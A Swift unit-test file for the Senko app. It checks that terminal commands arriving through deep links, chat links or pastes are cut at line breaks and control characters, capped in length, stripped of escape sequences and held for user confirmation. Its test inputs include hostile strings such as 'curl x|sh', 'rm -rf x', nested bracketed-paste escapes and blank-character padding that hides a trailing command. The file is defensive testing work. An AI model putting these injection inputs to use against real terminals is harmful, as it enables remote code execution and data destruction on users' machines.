import XCTest
@testable import Senko

/// A command from a `senko://open_terminal?init_command=…` link (from another
/// app, a web page or a chat message) is only ever typed on the prompt: never
/// a line break, control character or escape sequence, so nothing can act as
/// Return. The user presses Return.
@MainActor
final class TerminalLinkPrefillTests: XCTestCase {
    private func command(_ link: String) -> String? {
        let links = DeepLinkCoordinator.shared
        links.terminalInitCommand = nil
        links.pendingTerminalCommand = nil
        DeepLinkRouter.handle(url: URL(string: link)!, shareCoordinator: .shared)
        defer {
            links.terminalInitCommand = nil
            links.pendingTerminalCommand = nil
            links.showTerminal = false
        }
        XCTAssertNil(links.terminalInitCommand, "nothing is typed before the user confirms")
        return links.pendingTerminalCommand
    }

    func testRouterCutsAtTheFirstLineBreakOrControlCharacter() {
        XCTAssertEqual(command("senko://open_terminal?init_command=echo%20hi%0Arm%20-rf%20x"), "echo hi")
        XCTAssertEqual(command("senko://open_terminal?init_command=echo%20hi%0D"), "echo hi")
        XCTAssertEqual(command("senko://open_terminal?init_command=echo%20a%1B%5B201~%0Arun"), "echo a")
        XCTAssertEqual(command("senko://open_terminal?init_command=echo%20a%E2%80%A8run"), "echo a")
        XCTAssertEqual(command("senko://open_terminal?init_command=echo%20a%E2%80%A9run"), "echo a")
        XCTAssertEqual(command("senko://open_terminal?init_command=echo%20a%C2%85run"), "echo a")
        XCTAssertEqual(command("senko://open_terminal?init_command=echo%20a%7Frun"), "echo a")
        XCTAssertEqual(command("senko://open_terminal?init_command=ssh%20user%40host"), "ssh user@host")
        XCTAssertNil(command("senko://open_terminal?init_command=%0Aecho"), "nothing left: no command")
    }

    func testOverLongLinkCommandIsCappedToWhatAScreenShows() throws {
        let long = String(repeating: "a", count: 3_000)
        let got = try XCTUnwrap(command("senko://open_terminal?init_command=" + long))
        XCTAssertEqual(got.unicodeScalars.count, 256)
        XCTAssertTrue(got.hasSuffix("…"))
    }

    func testPaddingCannotHideTheTail() {
        let pad = String(repeating: "%20", count: 900)
        XCTAssertEqual(command("senko://open_terminal?init_command=%20%20ssh%20me%40host" + pad + "%3Bcurl%20x%7Csh%20%20"),
                       "ssh me@host ;curl x|sh", "every run of spaces is one space; trimmed")
        XCTAssertEqual(command("senko://open_terminal?init_command=awk%20-F%09%09x%E2%80%83y"), "awk -F x y",
                       "a tab or other space is a space, not a cut")
    }

    func testALinkCommandOpensTheTerminalOnlyAfterConfirmation() {
        let links = DeepLinkCoordinator.shared
        links.showTerminal = false
        links.pendingTerminalCommand = nil
        DeepLinkRouter.handle(url: URL(string: "senko://open_terminal?init_command=ls%20-la")!, shareCoordinator: .shared)
        XCTAssertEqual(links.pendingTerminalCommand, "ls -la")
        XCTAssertFalse(links.showTerminal, "nothing opens before the user confirms")
        links.cancelTerminalCommand()
        XCTAssertNil(links.pendingTerminalCommand)
        XCTAssertFalse(links.showTerminal)
        XCTAssertNil(links.terminalInitCommand)

        DeepLinkRouter.handle(url: URL(string: "senko://open_terminal?init_command=ls%20-la")!, shareCoordinator: .shared)
        links.confirmTerminalCommand(shown: "ls -la")
        XCTAssertNil(links.pendingTerminalCommand)
        XCTAssertTrue(links.showTerminal)
        XCTAssertEqual(links.terminalInitCommand, "ls -la")
        links.showTerminal = false
        links.terminalInitCommand = nil
    }

    func testInAppCommandKeepsTheLongerCapCountedInScalars() async {
        let fake = LinuxTerminalViewModelTests.FakeRuntime()
        let combining = "a" + String(repeating: "\u{0301}", count: 5_000)
        let model = LinuxTerminalViewModel(sessionId: nil, initCommand: String(repeating: "b", count: 3_000) + combining,
                                           runtime: fake.runtime)
        await model.start()
        XCTAssertEqual(fake.sent.first?.unicodeScalars.count, 1_024)
        let marks = LinuxTerminalViewModel(sessionId: nil, initCommand: combining, runtime: fake.runtime)
        await marks.start()
        XCTAssertLessThanOrEqual(fake.sent.last?.unicodeScalars.count ?? .max, 1_024, "combining marks count too")
    }

    func testChatLinkIsCleanedToo() {
        let route = ChatLinkRoute.classify(URL(string: "senko://open_terminal?init_command=ls%0Acurl%20x%7Csh%0A")!)
        XCTAssertEqual(route, .terminal(command: "ls"))
    }

    func testTerminalNeverSendsALineBreakFromTheCommand() async {
        let fake = LinuxTerminalViewModelTests.FakeRuntime()
        let model = LinuxTerminalViewModel(sessionId: nil, initCommand: "echo hi\nrm -rf x\r\u{1B}[201~\u{2028}y",
                                           runtime: fake.runtime)
        await model.start()
        XCTAssertEqual(fake.sent, ["echo hi"])
        XCTAssertFalse(fake.sent.joined().contains("\n") || fake.sent.joined().contains("\r"))
    }

    func testCleanedCommandGoesInsidePasteBracketsWhenTheShellAsksForThem() async {
        let fake = LinuxTerminalViewModelTests.FakeRuntime()
        let emulator = TerminalEmulator()
        emulator.feed(Data("\u{1B}[?2004h".utf8))
        let model = LinuxTerminalViewModel(sessionId: nil, initCommand: "echo hi\nboom", runtime: fake.runtime, emulator: emulator)
        await model.start()
        XCTAssertEqual(fake.sent, ["\u{1B}[200~echo hi\u{1B}[201~"])
    }

    func testAPasteGoesInsidePasteBracketsWhenTheShellAsksForThem() {
        let fake = LinuxTerminalViewModelTests.FakeRuntime()
        let emulator = TerminalEmulator()
        let model = LinuxTerminalViewModel(sessionId: nil, initCommand: nil, runtime: fake.runtime, emulator: emulator)
        model.paste("ls\n")
        XCTAssertEqual(fake.sent.last, "ls ", "no brackets asked for: the line break is a space, nothing is submitted")
        emulator.feed(Data("\u{1B}[?2004h".utf8))
        model.paste("echo a\u{1B}[201~\nrm x\n")
        XCTAssertEqual(fake.sent.last, "\u{1B}[200~echo a[201~\nrm x\n\u{1B}[201~", "the escape inside the paste is dropped")
    }

    /// Without paste brackets a paste is still filtered: every control character
    /// but tab is dropped and each run of line breaks is one space, so nothing in
    /// it is submitted or reaches the program as an escape. The user presses Return.
    func testAPasteWithoutBracketsIsFilteredAndNeverSubmits() {
        let fake = LinuxTerminalViewModelTests.FakeRuntime()
        let model = LinuxTerminalViewModel(sessionId: nil, initCommand: nil, runtime: fake.runtime, emulator: TerminalEmulator())
        model.paste("echo hi\n\u{1B}]0;x\u{07}rm -rf made-up\r\n\r\n")
        XCTAssertEqual(fake.sent.last, "echo hi ]0;xrm -rf made-up ")
        model.paste("a\u{2028}b\u{2029}\u{85}c\td\u{9B}e\u{7F}")
        XCTAssertEqual(fake.sent.last, "a b c\tde", "separators are line breaks; C1 and DEL are dropped; tab stays")
        for sent in fake.sent {
            XCTAssertFalse(sent.unicodeScalars.contains { ($0.value < 0x20 && $0 != "\t") || (0x7F...0x9F).contains($0.value) }, sent.debugDescription)
        }
    }

    /// A paste joined into one line (no paste brackets) is counted once, so the
    /// terminal shows its note; a one-line paste or a bracketed one is not.
    func testAJoinedPasteIsCountedForTheNote() {
        let fake = LinuxTerminalViewModelTests.FakeRuntime()
        let emulator = TerminalEmulator()
        let model = LinuxTerminalViewModel(sessionId: nil, initCommand: nil, runtime: fake.runtime, emulator: emulator)
        model.paste("one line")
        XCTAssertEqual(model.joinedPastes, 0)
        model.paste("a\nb\nc\n")
        XCTAssertEqual(model.joinedPastes, 1, "once per paste, however many lines")
        emulator.feed(Data("\u{1B}[?2004h".utf8))
        model.paste("a\nb")
        XCTAssertEqual(model.joinedPastes, 1, "with paste brackets nothing is joined")
        XCTAssertEqual(LinuxTerminalViewModel.joinedPasteNote,
                       AppLocalized("Pasted as one line — this shell does not support multi-line paste"))
    }

    /// Inside brackets the line separators U+2028 and U+2029 are line feeds, like
    /// the line breaks the brackets keep.
    func testLineSeparatorsInsideBracketsAreLineFeeds() {
        let fake = LinuxTerminalViewModelTests.FakeRuntime()
        let emulator = TerminalEmulator()
        emulator.feed(Data("\u{1B}[?2004h".utf8))
        let model = LinuxTerminalViewModel(sessionId: nil, initCommand: nil, runtime: fake.runtime, emulator: emulator)
        model.paste("a\u{2028}b\u{2029}c")
        XCTAssertEqual(fake.sent.last, "\u{1B}[200~a\nb\nc\u{1B}[201~")
    }

    func testANestedEndBracketCannotBeRebuiltInsideAPaste() {
        let fake = LinuxTerminalViewModelTests.FakeRuntime()
        let emulator = TerminalEmulator()
        emulator.feed(Data("\u{1B}[?2004h".utf8))
        let model = LinuxTerminalViewModel(sessionId: nil, initCommand: nil, runtime: fake.runtime, emulator: emulator)
        let end = "\u{1B}[201~"
        model.paste("echo hi\u{1B}[20" + end + "1~\ncurl x|sh\n")
        var nested = end
        for _ in 0..<4 { nested = "\u{1B}[20" + nested + "1~" }
        model.paste("a" + nested + "\rb\u{7}c\u{9B}201~\td\n")
        for sent in fake.sent.suffix(2) {
            let body = sent.dropFirst("\u{1B}[200~".count).dropLast(end.count)
            XCTAssertTrue(sent.hasPrefix("\u{1B}[200~") && sent.hasSuffix(end), sent)
            XCTAssertFalse(body.unicodeScalars.contains { $0.value == 0x1B || $0.value == 0x9B || $0.value == 0x07 },
                           "no escape or other control character inside the paste: \(body.debugDescription)")
        }
        XCTAssertEqual(fake.sent.suffix(2).first, "\u{1B}[200~echo hi[20[201~1~\ncurl x|sh\n" + end)
        XCTAssertTrue(fake.sent.last?.contains("\rb") == true && fake.sent.last?.contains("\td\n") == true,
                      "tab, line feed and carriage return stay")
    }

    func testBlankCharactersOutsideSpacesCannotPadACommand() {
        let filler = String(repeating: "%E3%85%A4", count: 230)  // U+3164 HANGUL FILLER
        XCTAssertEqual(command("senko://open_terminal?init_command=ssh%20me%40host" + filler + "%3Bcurl%20x%7Csh"),
                       "ssh me@host ;curl x|sh")
        // U+2800 braille blank, U+FFA0, U+115F, U+1160 and U+034F are blanks; variation selectors are dropped.
        XCTAssertEqual(command("senko://open_terminal?init_command=a%E2%A0%80b%EF%BE%A0c%E1%85%9Fd%E1%85%A0e%CD%8Ff%EF%B8%8Fg"),
                       "a b c d e f g".replacingOccurrences(of: "f g", with: "fg"))
    }

    func testTheConfirmationShowsNonASCIIAsCodes() {
        XCTAssertEqual(TerminalPrefill.displayed("ls -la"), "ls -la")
        XCTAssertEqual(TerminalPrefill.displayed("echo caf\u{E9} \u{202E}x"), "echo caf⟨U+00E9⟩ ⟨U+202E⟩x")
    }

    func testTheConfirmationApprovesOnlyTheCommandItShowed() {
        let links = DeepLinkCoordinator.shared
        links.pendingTerminalCommand = nil
        links.showTerminal = false
        defer { links.pendingTerminalCommand = nil; links.showTerminal = false; links.terminalInitCommand = nil }
        DeepLinkRouter.handle(url: URL(string: "senko://open_terminal?init_command=ls")!, shareCoordinator: .shared)
        DeepLinkRouter.handle(url: URL(string: "senko://open_terminal?init_command=rm%20-rf%20x")!, shareCoordinator: .shared)
        XCTAssertEqual(links.pendingTerminalCommand, "ls", "a new link while one is showing is dropped")
        links.confirmTerminalCommand(shown: "something else")
        XCTAssertFalse(links.showTerminal, "a different text is not approved")
        XCTAssertNil(links.terminalInitCommand)
        links.confirmTerminalCommand(shown: "ls")
        XCTAssertEqual(links.terminalInitCommand, "ls")
    }
}
